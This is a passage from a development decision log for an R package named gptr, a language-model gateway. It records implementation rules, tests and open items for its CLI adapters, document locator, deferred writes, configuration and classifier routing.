  (`arg = "provider_id"`); hint and question use the provider's own id and origin.
- Done: P08 Task 9 guards use `egress_state()`, keeping the `.opts$context = "none"` exemption
  (D-114 item 3); P13 (D-115 item 3). Open: P19's `subagent_guards()` literal (plan line 822) must
  use `egress_state()`, not the `local` hint; P05's `provider_egress()` (`gptr_providers()`) still
  shows `ack` for a loopback Ollama while local-only is relaxed; it should follow item 2.
- Tests: test-gptr-config.R: 9 Task 4 blocks (effective endpoint, relaxed Ollama, no discovery, own
  id, question, record keeps the others, another process's acknowledgement kept, run without a
  human, run snapshot) and the split hint test; +76 expectations. Evidence: progress/P08.md Task 4.

## D-100 - P15 write consent and S2: refusal names the tool, non-object S2 is a miss, remembered target checked (2026-10-04)
- Rule: `R/doc-replay.R` Task 7:
  1. `doc_control_guard()` fills `gptr_error_permission`'s `tool` from `run$tool_call$name` (else
     `"r"`) (IC-53, contract 2.2), keeping the one-shot `run$signal$control` token protocol (an L4
     copy; `control_check()` is L6).
  2. `s2_get()` returns the record only when it is a named list, else `NULL` (contract 11.9).
  3. `doc_project_entry(pf, key, name)` reads `record` and `transcript` entries with `[[`; a value
     that is not a JSON object is absent; a target counts only as one non-empty string (contract
     11.3).
  4. `doc_remembered_target(pf)` returns the absolute target only when `doc_target_valid()` passes
     (IC-52: known document format, strictly inside `project_root()`, path class not `control`,
     `protected`, `critical`, `instructions`, `url` or `wildcard`); Task 8 obligations done (D-103
     item 3). A `gptr_doc()` binding may still name a document outside the root.
  Pinned: the S2 answer is redacted (`persist`) at ingress, the IC-74 provenance fields round-trip,
  and `s2_put()` writes to `s2_path(key)`.
- Contract-visible: `gptr_error_permission$tool` names the running tool; an S2 file that is not a
  JSON object is a cache miss.
- Tests: test-doc-replay.R: the 5 blocks under "Task 7 additions (... D-100)" (`^doc-replay$`
  PASS 52, plan 26). Evidence: progress/P15.md Task 7.

## D-101 - P20 cli-claude build: finite budget flags written as plain numbers; white-space-only text is no block (2026-10-04)
- Rule: P20 Task 5 `R/cli-claude.R` (architecture 8.3 argv):
  1. `pcli_claude_flags()` keeps a budget value only when it is positive and finite, and
     `pcli_claude_args()`, `pcli_claude_budgeted()` and `build()`'s `state$claude_flags` all use it:
     a non-finite value adds no flag and the child is unbudgeted (lives across runs; P06
     `budget_check()` stays authoritative, plan ambiguity 2); `--max-turns` is
     `max(1, floor(turns))`.
  2. `pcli_claude_content()` keeps a text or context block only when `nzchar(trimws(text))` (as P12
     `anthropic_user()`); input with no block left is the single `(no new input)` block.
  3. `pcli_claude_number()` writes both budget words with
     `format(x, scientific = FALSE, trim = TRUE, digits = 15, decimal.mark = ".", big.mark = "")`
     (cost rounded to 4 decimals), whatever `OutDec`, `digits` or `scipen` say.
- Contract-visible: none.
- Tests: test-cli-claude.R: "a budget that is not finite adds no flag; large and tiny budgets stay
  numbers", "the budget words are plain numbers whatever OutDec and digits say", "a budget that is
  not finite counts as none: that child lives across runs", "white-space-only text never becomes a
  content block" (+14 expectations over the plan; final PASS 52). Evidence: progress/P20.md Task 5.
- Open: none for Windows stdin (2026-10-19): a fresh child's first user line (history and base64
  images) is unbounded, and a 200 KB one reaches the fake claude child through the owned Windows
  writer on hosted Windows (D-019 item 5 status; test-cli-claude.R "a 200 KB first user line reaches
  the claude child intact").

## D-102 - P08 capture and argument validation: system1_images records, protected .opts refused, one-string choices (2026-10-04)
- Rule: P08 Task 5 `R/gptr-capture.R` (consumed by Tasks 8-9 and P13's classifier route):
  1. `.opts$system1_images` (IC-74, 07 section 4): a list of plain records
     `list(data = <non-empty raw>, mime = "image/png" | "image/jpeg" | "image/webp")` with exactly
     those fields; one bare record is a list of one; names are dropped and list order is the order
     of sending and hashing; a path, file name, base64 text or classed object is
     `gptr_error_invalid_argument`; model and adapter limits are P13's.
  2. `.opts$providers`, `.opts$egress` and `.opts$safety` are refused (`gateway_opts_reserved()`)
     even when a plugin registers `providers.*`, `egress.*` or `safety.*` setting specs (IC-74, 07
     sections 2.1 and 5; contract 11.2; D-094 item 9; `safety` is the run's frozen record, IC-53).
  3. `gateway_choice()` requires one string for `thinking`, `context`, `output`, `preset`,
     `backend`, `frontend` and `replay` (P01 `check_choice()` accepted the whole vector).
  4. `choices` is unique by label as P13 reads it: a fully named character vector gives labels by
     name (values are descriptions), else by value; at least two unique non-empty labels;
     logical-looking labels (`gptr_error_s1_labels`) and model option limits stay P13's
     (`s1_question_choice()`).
  5. `.opts$images` accepts a character vector of paths (one image each) and refuses a directory.
  6. `call_value(call, i)` checks that `call` is a `gptr_call` and checks `i`
     (`gptr_error_invalid_argument`); a value item read after `call_release()` is
     `gptr_error_internal`.
  7. `dot_sites()` and `dot_labels()` never bind an argument expression to a local, so an empty
     argument (`gptr("x", , big)`) is a dot without a symbol labelled `..i`; refusing it is Task 8's
     (met by D-113 item 1); `interpolate_prompt()` accepts an empty template.
- Contract-visible: none (implements 07 sections 2.1, 4 and 5; no section amended).
- Tests: test-gptr-capture.R: 10 tests in the Task 5 adaptations block (final PASS 178; the plan's
  12 tests give 65). Evidence: progress/P08.md Task 5.

## D-103 - P15 locator: calls told apart by their call, running documents own nested calls, safe console fallback (2026-10-04)
- Rule: P15 Task 8 `R/doc-locate.R` (with `R/doc-io.R` IDE queries and Task 6's
  `doc_ipynb_locate()`):
  1. Same-prompt pipeline steps are located as themselves (contract 11.5; ambiguity 28):
     `doc_by_identity()` keeps, among rows with the prompt hash, those whose identity parses to
     `sys.call()` (`doc_calls_have()`), else all; the `Rscript` execution counter is keyed by the
     candidate rows' prompt hash plus identity hashes; in notebooks `doc_nb_anchor()` always keeps
     `call0`, `doc_ipynb_locate()` narrows with `doc_by_identity()` and `doc_nb_cell()` finds the
     calling cell as a script does.
  2. A notebook call with a computed prompt is anchored by its call (11.5; ambiguity 27):
     `doc_nb_anchor()` stores the prompt hash as written (NA when computed) and the call when it is
     NA.
  3. `doc_transcript_target()` reads the remembered target through `doc_project_entry()` and
     `doc_remembered_target()` (IC-52; D-100 items 3 and 4); `doc_target_valid()` is TRUE only for
     one non-missing string.
  4. `doc_ask_transcript()` offers only targets that exist and returns NA (nothing remembered; ask
     again next turn) when nothing can be offered, `has_ui()` is false or `select()` throws (10.2
     row 22); a cancel stays "Nowhere"; with an active document and no workspace the question names
     it.
  5. The console fallback never throws: context items are read with `[[` and only one-name symbol
     items count (`doc_context_labels()`); the session id and console site are computed inside
     `tryCatch()`.
  6. The first finder that sees a running document (`source()` frame, knitr or Quarto,
     `Rscript --file=`) decides: a call it does not hold gets that document's site
     (`doc_site_base()`) with no stmt, anchor or block and `top_level = FALSE` (`format` NA for a
     document gptr cannot record), never the console (03 section 6.9.3; 11.5; IC-56); only a failing
     IDE location falls back to the console, and console calls nested in functions stay transcript
     turns (plan review row 16); the `source()` frame finder ignores `.active-rstudio-document`.
  7. `doc_rscript_file()` resolves a relative `Rscript --file=` from the launch directory (`PWD` on
     Unix), else the working directory (Windows, or `PWD` not absolute); the file must exist and
     have the `r` format; `R CMD BATCH` (`-f`) is unaffected.
  8. A computed prompt whose value equals a literal prompt is located as its own call (7.15):
     `doc_call_rows()` takes the rows that are the evaluated call when none of the prompt-hash rows
     is.
  9. A script sourced with `chdir = TRUE` is found from the `owd` of its `source()` or
     `sys.source()` frame (`doc_frame_file()`).
- Also: the site keeps `stmt`, `in_block`, `block` and `anchor` as named NULL fields (7.15);
  `doc_command_args()` wraps `commandArgs(FALSE)`.
- Known limits (as planned): under `Rscript` a call in a top-level loop and a later same-prompt
  top-level call share the counter; under knitr, Quarto and notebooks two identical calls in one
  chunk or cell are both located as the first; a script sourced without srcrefs from a srcref
  statement holding a same-prompt call is located at that statement.
- Contract-visible: none.
- Tests: test-doc-locate.R: 19 tests in the "Task 8 additions" and later Task 8 blocks; helper
  `local_no_running_document()` (mocks `doc_command_args()` and `doc_ide_available()`) is called by
  two plan tests (one added line each) and three additions; final PASS 202 (the plan expects 49).
  Evidence: progress/P15.md Task 8.
- Open: P15 Task 17's in-process tests that expect the console fallback must switch the `Rscript`
  and IDE finders off the same way.

## D-104 - P20 cli-claude normaliser: unknown usage stays unknown, no R condition escapes, stale turns never act (2026-10-04)
- Rule: P20 Task 6 normaliser in `R/cli-claude.R` (item 6 also `R/cli-common.R`):
  1. Unreported usage and cost are unknown (IC-74; D-015 point 3): `pcli_claude_usage()` cost is
     NULL (`cost_unknown()`) without `total_cost_usd`, else
     `list(input = NA, output = NA, cache_read = NA, cache_write = NA, total = <increase>)`; a
     reported 0 stays known; a bare `cache_creation_input_tokens` counts as 5-minute writes with
     `cache_write_1h = 0` (07 section 3.5), without it both are unknown; a count or total that is
     not one finite nonnegative number is unknown, and an invalid total leaves the cost baseline
     unchanged.
  2. No R condition escapes the normaliser (contract 8.1): `push()`, `finish()` and `fail()` turn an
     error into the turn's one terminal `error` event (class `internal`), as P12 `adp_normaliser()`;
     `stop_reason`, `terminal_reason`, `subtype` and the init `model` are read only as one string
     (`pcli_claude_chr()`); an error in `push()` also stops the child
     (`pcli_stop_child(state, wait_ack = FALSE)` after the turn closed).
  3. The FIFO job of a queued `tools/call` whose turn has ended answers "The gptr turn is over."
     without dispatching.
  4. The wall clock of an aborted run ends the turn with `pcli_fail(s, "aborted", ...)` (one
     terminal event, the message, the wire-log line) and then stops the child without an interrupt.
  5. `pcli_claude_control()` and `pcli_claude_mcp()`'s `answer()` build the control response before
     `pcli_send()`, so an error while building it reaches `push()` and ends the turn as in item 2.
  6. `pcli_turn_timer()` cancels a timer still in the state before arming the new turn's, and
     `pcli_turn_current(s)` guards `pcli_claude_timeout()` and the `pcli_claude_mcp()` FIFO job, so
     a turn P05 ended without its normaliser never acts on the session's next turn (the
     `pcli_codex_timeout()` follow-up is met by D-106 item 3).
- Contract-visible: none.
- Tests: test-cli-claude.R: 7 tests from "a result line's unreported usage and cost stay unknown,
  never zeros (IC-74)" to "a late timer or queued tools/call of an earlier turn leaves the next turn
  alone" (+72 expectations; with D-101, later plan counts for the file are 86 higher; final
  PASS 191). Evidence: progress/P20.md Task 6.
- Open: control responses (tool results, base64 plots) go through `write_all()` and, on Windows, the
  owned stdin writer (D-019 item 5 status); one larger than a 65536-byte writer chunk is not tested
  on Windows.

## D-105 - P08 identifiers: gptr_agent() list names, one exact mode, exact names win, R3 exception for closures (2026-10-04)
- Rule: P08 Task 6 identifier resolution in `R/gptr-capture.R` (contract 6.1.3;
  `identifier.resolve`; consumed by Tasks 8-9, P17, P19):
  1. `agents = list(stats = gptr_agent(...))` and `gptr::gptr_agent(...)` take their list names as
     `agent(...)` does (`agents_is_definition()`; IC-42; contract 6.1); a name the call gives itself
     is kept as R binds it (`agents_own_name()`: an argument named `name` or a prefix of it, else
     the first non-empty unnamed argument).
  2. `mode` is exactly one of `plan`, `manual`, `edits`, `auto` (contract 6.1): `ident_check_chr()`
     wants length 1 and `ident_whole()` checks `c()`/`list()` and `+name`/`-name` as a whole; an
     empty `c()` stays NULL; the refusal never echoes the value (contract 1.1).
  3. Exact names win: for skills, plugins, extensions and agents the alias mask binds the `_` and
     `.` spellings of a `-` name (IC-42) only when the spelling is no known name and `name_norm()`
     maps it to exactly one known name (`ident_mask_vals()`); a spelling of several names stays
     unbound in the mask and bare is `gptr_error_invalid_identifier` listing the candidates;
     `identifier_match()` returns an exact name first; other spellings (`Single_Cell`) resolve bare
     only.
  4. Empty or NA provider aliases never enter the identifier pool.
  5. `session_accessor_names()` returns P06's `session_accessors` (IC-71); P02's
     `kind_check_agent()` keeps its own list (L0 may not read L3).
  6. Exception to rule R3 (03 section 6.4): a function written inline in a mask, or made there by a
     factory, keeps the mask as its scope (it references the caller's frame as direct evaluation
     would); `ident_mask()` and `resolve_agents()` detach the mask, on error too, unless the
     returned value can reach it (`ident_holds_env()`, `ident_env_reaches()`: closure environments,
     environments, list elements, attributes and bound values up to the caller or a named
     environment, visited by address; unforced promises, non-empty dots and active bindings count as
     reaching, except an unsupplied formal's default, `ident_lazy_default()`; depth over 64 or over
     100000 steps counts as reaching); a forwarded default counts as supplied; a kept mask drops
     bindings that still hold their given value (alias strings, `agent`; names the expression
     assigned stay, and a promise of the mask forced later reads an alias name from the caller), and
     keeps the caller's arguments marked shared (IC-41).
- Also (IC-74): identifier resolution never discovers or prepares a model (07 section 2.1).
- Contract-visible: item 6 is a narrow exception to architecture 03 section 6.4 rule R3 (section not
  amended).
- Tests: test-gptr-capture.R: 12 tests in the "Task 6 adaptation tests" block (final PASS 357; the
  plan's 6 tests add 31, the adaptations 148). Evidence: progress/P08.md Task 6.

## D-106 - P20 cli-codex adapter: unknown cost, whole-number cap, safe normaliser, every write exec checked (2026-10-04)
- Rule: P20 Task 7 `R/cli-codex.R` (item 6 also `pcli_version_forget()` in `R/cli-common.R`):
  1. Codex's cost is unknown (NULL, `cost_unknown()`; IC-74; D-015 point 3); a count that is not one
     finite nonnegative number is NA; the uncached input (`input_tokens` minus cached and
     cache-write, 08 section 3.9) is NA when a part is unknown or the parts exceed the total; a
     reported cache-write count is all 5-minute writes (`cache_write_1h = 0`), without one both are
     unknown (as D-104 item 1); a non-object `usage` is unknown; reported zeros stay known.
  2. The turn cap is a whole number of at least 1: a non-finite budget counts as none (as D-101
     item 1) and the cap falls back to `gptr.max_turns`; a value above the integer range is
     `.Machine$integer.max`; a `gptr.max_turns` that is not a positive number gives 50 (`Inf` means
     no practical cap).
  3. `pcli_codex_timeout()` returns at once when its exec is not the current turn
     (`pcli_turn_current()`, D-104 item 6); in an aborted run the wall clock, or a line that still
     reaches the normaliser, ends the exec as `aborted` and stops the child (`pcli_codex_abort()`).
  4. No R condition escapes the normaliser (contract 8.1; as D-104 item 2): `push()`, `finish()` and
     `fail()` turn an error into the exec's one terminal `error` event (class `internal`); an error
     in `push()` also stops the exec.
  5. Events are read only by their 08 section 3.9 JSON types (`pcli_codex_chr()`,
     `pcli_codex_why()`); anything else is ignored or unknown, and a `file_change` lists only the
     paths it names.
  6. `pcli_codex_windows_ready()` caches answers and timeouts only: a probe run that could not start
     or had no exit status is not ready for this exec and not cached (as D-095 item 1);
     `pcli_version_forget()` drops the cached answer, so `gptr_providers(check = TRUE)` probes
     again; the probe command stays UNCERTAIN (ambiguity 9).
  7. The control-file check never fails an exec (8.1, IC-54, IC-65): each entry is hashed alone
     (`pcli_control_digest()`), one that cannot be hashed gets `link:<target>` or
     `unreadable:<size> <modification time>` (Windows: D-137 item 2), a dangling fixed control path
     is listed; a failed check gives no paths and its reason (`pcli_codex_after()`), the exec still
     ends with its terminal event and `gptr_warning_cli_sandbox` says the files were not checked;
     the wall clock is wrapped as `push()`; an exec gptr stops has Codex stopped before the check
     and the terminal event.
  8. Every workspace-write exec is checked (IC-54, IC-65): (a) `build()` first runs
     `pcli_codex_settle()` on a baseline still set and warns before `start`; (b) the `internal` end
     checks after the stop and warns after its terminal event, never signalling; (c) a check result
     stays on the exec until reported (`pcli_codex_report()`); (d) the baseline records its project
     root (`codex_root`) and the check hashes that root; (e) builtin:cli's `agent_end` and
     `session_shutdown` hooks run `pcli_codex_settle()` after stopping a child (P20 Task 9).
- Contract-visible: none.
- Tests: test-cli-codex.R: 15 tests in the three D-106 blocks (+155 expectations, final PASS 226;
  the symbolic-link and permission tests skip where those are unavailable); test-cli-common.R:
  item 8(e) (1 test). Evidence: progress/P20.md Tasks 7, 9.
- Open: the Windows probe is not verified. The prompt's `write_all()` on Windows is (2026-10-19): a
  200 KB prompt reaches the fake codex through the owned writer on hosted Windows (D-019 item 5
  status; test-cli-codex.R).

## D-107 - P15 writer: patched blocks carry their written sha, fallback blocks are recorded under the transcript (2026-10-04)
- Rule: P15 Task 9 `R/doc-blocks.R`; the contract 7.15 interface is unchanged; new internal helpers
  `doc_patch_sha(lines, id)` and `doc_header_set_sha(line, sha)`:
  1. A block a `document_write` hook patched carries the sha of its body as written (11.5):
     `doc_patch_sha()` recomputes it in a notebook cell's `metadata.gptr` or in the header of the
     one marker block with that id (else nothing changes); `doc_header_set_sha()` changes only the
     value of each `sha=` pair `doc_parse_kv()` reads, keeping the hook's text (10.4); a header
     without `sha=` gets one after its last `model`/`date`/`prompt` pair, else at the end; the
     `gptr.doc_block` entry and the result carry the new sha.
  2. A block the transcript fallback wrote after a format error is recorded under the transcript
     (4.6 `gptr.doc_block` `doc`; 10.2 row 18): `doc_upsert_fallback()` returns the transcript's
     site (`res$site`, removed before return) and `doc_after_write()` records the entry, the S2
     answers and the `gptr_source()` log there.
  3. A child without an answer (NA text, D-068 item 8) is not cached in S2 (IC-47); replaying it is
     a miss (`auto` runs it, `replay` errors `not_recorded`).
  4. `doc_upsert()` writes `file` and `transcript` sites, queues `pending`/`deferred` ones
     (`doc_pending_add()`, D-109) and sends any other backend to the editor writer
     (`doc_ide_upsert()`, D-117; D-158).
- Also (IC-74, 07 section 6): consent is checked first; S2 keeps the model tag of the block and each
  child (`ollama/qwen3:8b`) and answers redacted by `s2_put()`.
- Contract-visible: none (`doc_upsert(site, block_lines, block_id = NULL)` ->
  `list(action, block_id, lines, backend)` unchanged).
- Tests: test-doc-blocks.R: 6 tests in the "Task 9 adaptations" block (+43 expectations over the
  plan, on top of D-062 and D-068; final PASS 340). Evidence: progress/P15.md Task 9.

## D-108 - P08 gptr_config() and gptr_init(): protected local_only, whole objects, early checks, LF, trust kept (2026-10-04)
- Rule: Task 7's `gptr_config()`, `gptr_init()` and helpers (`R/gptr-config.R`) differ from the plan
  literal:
  1. A project scope never takes `providers.<id>.local_only = FALSE` (IC-74; 07 section 5):
     `gptr_config()` refuses it (`gptr_error_invalid_argument`, `arg = ".scope"`, naming
     `.scope = "user"` or `"session"`) instead of storing a value the layers ignore (contract 6.2;
     D-094 item 1); `TRUE` and other provider fields are written; user and session scopes relax it;
     model code is refused at every scope (IC-53).
  2. `providers` and `egress` are written only as whole objects: a dotted key below them is refused
     at every scope (`arg` = the key), as `.opts` refuses them (D-102 item 2); the layers never read
     such a key (D-094 item 9).
  3. A malformed filter is refused before anything is written (04 10.1): P02's `registry_filter_rx`
     form check runs with the other value checks; P02's refusals (IC-53) stay diagnostics.
  4. Identifier refusals name the setting: `small_model` and `system1` report their own key, never
     `"model"`.
  5. `.scope` is one string (Task 5's `gateway_choice()`, not P01's `check_choice()`).
  6. Templates and the `.Rbuildignore` line are written as LF lines with one final newline through
     `write_atomic()` (contract 11).
  7. `gptr_init()`'s own `settings.json` write re-fingerprints (IC-52): written under the short lock
     (IC-71) and handed to `trust_carry()` (shared with `settings_write()`); a recorded trust gets
     the new fingerprint, an in-process decision is kept, a gated file changed beside the write (or
     a voided trust) still lapses.
  8. A `choice` setting takes one value: the core validators use `gateway_choice()`, so
     `gptr_config(context = c(...))` is refused (`arg` = the setting).
- Contract-visible: new `gptr_config()` refusals (`gptr_error_invalid_argument`) of items 1-5 and 8;
  no section amended. D-099 item 8's Task 4 skip is removed (the egress hint test runs through
  `gptr_config()`).
- Tests: test-gptr-config.R: 9 "Task 7 adaptations" blocks ("a project never relaxes the protected
  local-only control by gptr_config()" to "a choice setting takes one of its values, never the whole
  set"). Evidence: progress/P08.md Task 7.

## D-109 - P15 deferred and pending writes: pid reuse, run locks, live scripts, notebooks, private sidecars (2026-10-04)
- Rule: Task 10 (`R/doc-io.R`) keeps the plan's produced interfaces; new `@noRd` helpers
  `doc_pending_reconcile()`, `doc_script_running()` and `doc_rscript_running()` (`R/doc-locate.R`,
  shared with `doc_site_rscript()`); `doc_upsert()` dispatches `deferred` and `pending` sites to
  `doc_pending_add()` (D-107 item 4 met):
  1. A sidecar of an earlier process with this pid is a dead one (IC-51): P04's
     `pid_alive(pid, create_time)` decides for every pid (pid alone when the creation time is
     unknown).
  2. A deferred run's lock is held together with its exit finalizer: `doc_finalizer_ensure()` runs
     as soon as the lock is held.
  3. The script this process runs under Rscript is never written before exit (IC-51; report 14
     section 2.1.2): when `doc_script_running(path)` (run lock held or `Rscript --file=` names it),
     `doc_recover()` adopts a dead run's upserts into this run's deferred writes and `doc_sync()`
     adopts, gives a notice and returns 0.
  4. A pending record forgets blocks another R process synced (IC-50): `doc_pending_reconcile()`
     keeps only the upserts this process's sidecar still holds (none when it is gone) before a
     pending block is queued or synced; a sidecar another process wrote meanwhile leaves the record
     as it was.
  5. When `JPY_SESSION_NAME` names no existing file, each notebook in the kernel's working directory
     counts as attached (IC-50: gptr never writes the open notebook); a named existing file decides
     as before.
  6. `doc_recover()` and `doc_sync()` normalise the path first, so recovered paths stay absolute.
  7. The sidecar is replaced whole (IC-51): `doc_sidecar_write()` writes `serialize_leaf()` bytes
     (identical to `save_rds()`'s) through P01's `write_atomic()`.
  8. A sidecar is read only as this user's private record for its own document (IC-51, IC-52): on
     Unix owned by the effective uid with no group or other mode bits (`doc_sidecar_trusted()`; a
     rejected file never reaches `readRDS()`, CVE-2024-27322), `path_key(rec$doc)` the document's,
     kind `deferred` or `pending`, every upsert with a block-grammar id, character lines, the
     document's own `r`/`ipynb` format and no `site$path` naming another file
     (`doc_sidecar_valid()`, `doc_sidecar_upsert_ok()`); a rejected file is removed before writing;
     an unreadable sidecar leaves the pending record as is; recovery asks no consent again; on a
     Unix file system that ignores modes nothing is recovered.
  9. This run's upserts are applied before adopted ones (IC-51): `doc_upserts_adopt()` marks and
     appends adopted upserts, `doc_upserts_push()` queues own ones before them; stored order is
     newest process first.
  10. The sidecar lives in the document's own project: `doc_sidecar_path()` uses
      `workspace_dir(dirname(path)) %||% doc_root()`.
  11. An upsert whose sidecar write failed is not queued: `doc_pending_add()` and
      `doc_recover(defer = TRUE)` write the sidecar before the in-memory record; `doc_upsert()`
      reports it `failed` (possibly with a transcript fallback); `doc_recover(defer = TRUE)`
      registers the finalizer as soon as it holds the lock (item 2).
  12. A sync never writes a live run's script (IC-51): `doc_sync()` refuses a `deferred` record
      whose owner is alive (`doc_sidecar_live()`: a notice, 0); pending (Jupyter) records still sync
      from other sessions (IC-50).
  13. A call's newest queued block is the one written (IC-50): `doc_upserts_drop_call()` drops this
      process's queued upserts for the call the new upsert's site locates (same statement or cell,
      call position and anchored prompt hash) before queueing it; the queue is not reordered
      (several calls of one statement or cell keep their order; adopted upserts keep item 9's);
      `doc_apply_upserts()` returns `list(applied, superseded, conflicts)`, `applied` holding only
      written blocks.
  14. When `JPY_SESSION_NAME` names no existing file, a notebook this process holds a pending record
      for also stays attached after `setwd()` (IC-50).
  15. Only `.ipynb` files are notebooks: `doc_notebook_attached()` is FALSE for other formats.
- Contract-visible: none amended; `doc_apply_upserts()` gains `superseded` over the plan's
  `list(applied, conflicts)`. IC-74: consent is checked before anything is queued (no sidecar, no
  lock without it); a local model's tag survives the sidecar.
- Tests: test-doc-io.R: the plan's 5 Task 10 blocks (verbatim except the fixture path resolved
  before `local_project()`) + 16 (8 adaptations, 4 for items 8-11, 4 for items 12-15). Evidence:
  progress/P15.md Task 10.
- Open: `doc_lock_dir()` (Task 4) still follows the working directory; with array jobs the lock
  holder writes the shared script at exit while siblings may run it (on Unix the atomic rename
  should keep their open script on the old inode, unverified; the in-place fallback cannot); a
  consented regeneration of a hand-edited notebook cell is a conflict at sync; two kernels on one
  notebook overwrite each other's pending sidecar.

## D-110 - P13 System 1 states: POSIXlt, row records, I() lists, classed names, state cap, copy safety (2026-10-04)
- Rule: Task 7 (`R/s1-route.R`) follows the batch rule (architecture 4.1.5), contract 3.1/7.13
  (`gptr.s1_state_max`) and copy safety (architecture 6.4 R1, R4); `s1_test_call()` is restored in
  `tests/testthat/fixtures/jev/harness.R` (now that P08's `call_new()` exists, 24be22b):
  1. A POSIXlt vector counts as atomic: one state per element, formatted like POSIXct, read
     component by component (`s1_lt_n()`, `s1_lt_take()`).
  2. Row records (`s1_df_record()`, `s1_cell()`) read row `i`: an atomic matrix column
     `col[i, , drop = TRUE]` (a named row is an object), a list-matrix column element by element
     (`s1_list_row()`), a nested data frame its own row record (inner names kept), a POSIXlt column
     element `i`; list columns, `I(list(...))` included, use `.subset2()`.
  3. A list whose only class is AsIs is walked in place like a plain list (at most 100 elements,
     three levels); a larger one is described.
  4. The whole session state is cut to `gptr.s1_state_max` and ends in `...`; the answer is still
     cut first.
  5. Classed elements are sent without their names (`s1_element()`); the names stay on the list of
     states, so the state and cache key do not depend on the class.
  6. No temporary container points at the user's elements: POSIXlt, nested data-frame and
     list-matrix values are read with `.subset2()`, never `[`, `length()` or `format()` (which
     unclass); base R copies a named POSIXlt's components on its next edit anyway, which tracemem
     cannot test.
- Contract-visible: none.
- Tests: test-s1-route.R: the plan's 9 Task 7 blocks unchanged + 8 "Task 7 beyond the plan" blocks.
  Evidence: progress/P13.md Task 7.

## D-111 - CI hosted fixes: path_ext() without basename(), path_norm() ~ first, no line-end conversion, UTF-8 (2026-10-04)
- Rule: hosted R CMD check failures on R 4.6.1, devel, Windows and the connections job at `0398aee`,
  `bdf7c18` and `01e13a5` (Task CI-5):
  1. File extensions are read by P01's `path_ext()` and `path_sans_ext()` (IC-62), never
     `tools::file_ext()`/`file_path_sans_ext()` (R 4.6 calls `basename()`, which stops on a marked
     UTF-8 name in a non-UTF-8 locale): the ASCII alphanumeric run after the last dot of the last
     component, with a non-dot character before that dot; "/" and "\\" separate components on every
     OS; a path ending in a separator has no extension (`path_sans_ext()` returns it unchanged); R
     4.6's rule on every R (`.Rprofile` has none). Used by `find_relevance()`, `read_token_class()`,
     `read_binary_text()`, `spec_result_images()` and `gateway_image_blocks()`; a lint rule forbids
     `file_ext`/`file_path_sans_ext` in R/, called or passed (FIX5-LINT).
  2. `path_norm()` expands `~` before it turns backslashes into slashes (IC-63), so it gives forward
     slashes whatever `user_home()` returns.
  3. `.gitattributes` `* -text`: no line-end conversion on checkout or check-in (Windows
     `core.autocrlf`); CRLF fixtures keep CRLF; R CMD build leaves the file out.
  4. On Windows the non-ASCII name tests keep R's UTF-8 locale (`local_name_locale()`,
     `helper-locale.R`; skip if not UTF-8); macOS and Linux keep the C locale. Amends D-057's "in
     any locale".
- Contract-visible: none; IC-71 relevance classes, the read tool's estimator classes and image file
  types (`images`, `.opts$images`) change only for such names.
- Tests: test-utils-paths.R: "path_norm() expands '~' before it turns backslashes into slashes
  (CI-5)", "path_ext() and path_sans_ext() follow R 4.6's rule without basename() (CI-5)";
  test-zzz.R: ".gitattributes turns off line-end conversion for every file (CI-5)";
  test-tool-search.R and test-tool-read.R non-ASCII blocks; test-lint-rules.R: the `file_ext` rule.
  Evidence: progress/infra.md Task CI-5, progress/simplicity.md FIX5-LINT.

## D-112 - P09 builtin:workspace: baseline in the live memo, previews remember nothing, homeless label (2026-10-04)
- Rule: Task 10 (`R/env-snapshot.R`); names, placements, orders, budgets, signatures and the plan's
  8 blocks unchanged:
  1. The workspace baseline is one environment per live session under `gptr_workspace` in
     `session_live(s)$memo` (`env_memory()`), shared by the block providers and the `agent_end`
     hook, memory only and never persisted; without a live session `ctx$state()`, else a fresh
     environment.
  2. A prompt preview changes nothing (D-079): `env_remember()` returns at once when `input$preview`
     is set; the block text is unchanged.
  3. A session without a home (`home_label()` `"<none>"`) is labelled by the environment listed
     (`globalenv` or `<environment>`).
- Contract-visible: none.
- Tests: test-env-snapshot.R: "block providers and the agent_end hook of a session share one
  baseline", "a prompt preview leaves the workspace baseline and the history log alone", "the env
  attribute is the session's home label unless the session has none"; test-prompt-sections.R: P07's
  two floor tests ("the floor counts the project instructions the frozen audience will be sent
  (IC-52)", "cut re-injection budgets are recorded in gptr.frozen and survive a restore (IC-71)")
  hide the `skill_content` block with `local_no_skill_block()` (expectations and P07 code
  unchanged). Evidence: progress/P09.md Task 10.

## D-113 - P08 gateway closure: empty dots refused, routing by model-level type, exports taken in Task 12 (2026-10-04)
- Rule: Task 8 (`R/gptr-gateway.R`); the plan's 20 tests verbatim except the alias test's once-key
  reset:
  1. An empty dot argument is refused before any dot is read (D-102 item 7): `dot_empty(exprs)`;
     `gptr_error_invalid_argument`, `arg = "..."`, message `Argument <i> of the dots is empty.`; an
     empty named formal keeps its default.
  2. Routing follows the model-level type (IC-74; 07 section 2): `gateway_model_type(model)` through
     P05's pure `model_resolve(ref, strict = FALSE)` (Clef and `jev` `"classifier"`, a provider spec
     its first model's type, routers `"router"`, `NULL`/unresolved/malformed NA; never discovers or
     signals); a call with a prompt and a classifier model that no route handled is
     `gptr_error_not_available` (`member = "route:classifier"`, `provided_by = "builtin:system1"`,
     the message says the model is decision-only); Task 9's `nested`, `continue` and `new` decline
     classifier models.
  3. Closed (2026-10-05, P08 Task 12): `export(gptr)`, the six `S3method(..., gptr_gateway)` lines
     (`$`, `$<-`, `[[`, `[[<-`, `print`, `utils::.DollarNames`), the five verb exports (`gptr_step`,
     `gptr_wait`, `gptr_steer`, `gptr_cancel`, `gptr_on`) and their six Rd pages were deferred from
     Task 8 and taken in Task 12 from a `document` run on a `git archive` copy of `718659d`; R CMD
     check runs every example offline, including P06's and P13's
     `@examplesIf exists("gptr", mode = "function")` (0 errors, 0 warnings, 1 note).
- Contract-visible: item 1's refusal and message; item 2's `not_available` replaces the plan's
  `gptr_error_internal`; no section amended.
- Tests: test-gptr-gateway.R: "an empty argument is refused before any dot is read", "routes select
  by the model-level type, without discovery", "without the classifier route a decision-only model
  is not_available (IC-74)". Evidence: progress/P08.md Task 8, Task 12.

## D-114 - P08 gateway_run(): decision-only models, frozen ollama_local_only, endpoint egress, replay =, colon ids (2026-10-05)
- Rule: Task 9 (`gateway_run()`, the `builtin:gateway` routes, the guards, `router.call`); the
  plan's 30 tests verbatim except item 7:
  1. `nested`, `continue` and `new` match only when `gateway_model_type()` is not `"classifier"`
     (`route_conversational()`; IC-74, D-113 item 2), so Clef, Clef Flash, `jev` or a classifier
     spec reaches P13's `classifier` route (order 10) or the dispatcher's
     `gptr_error_not_available`.
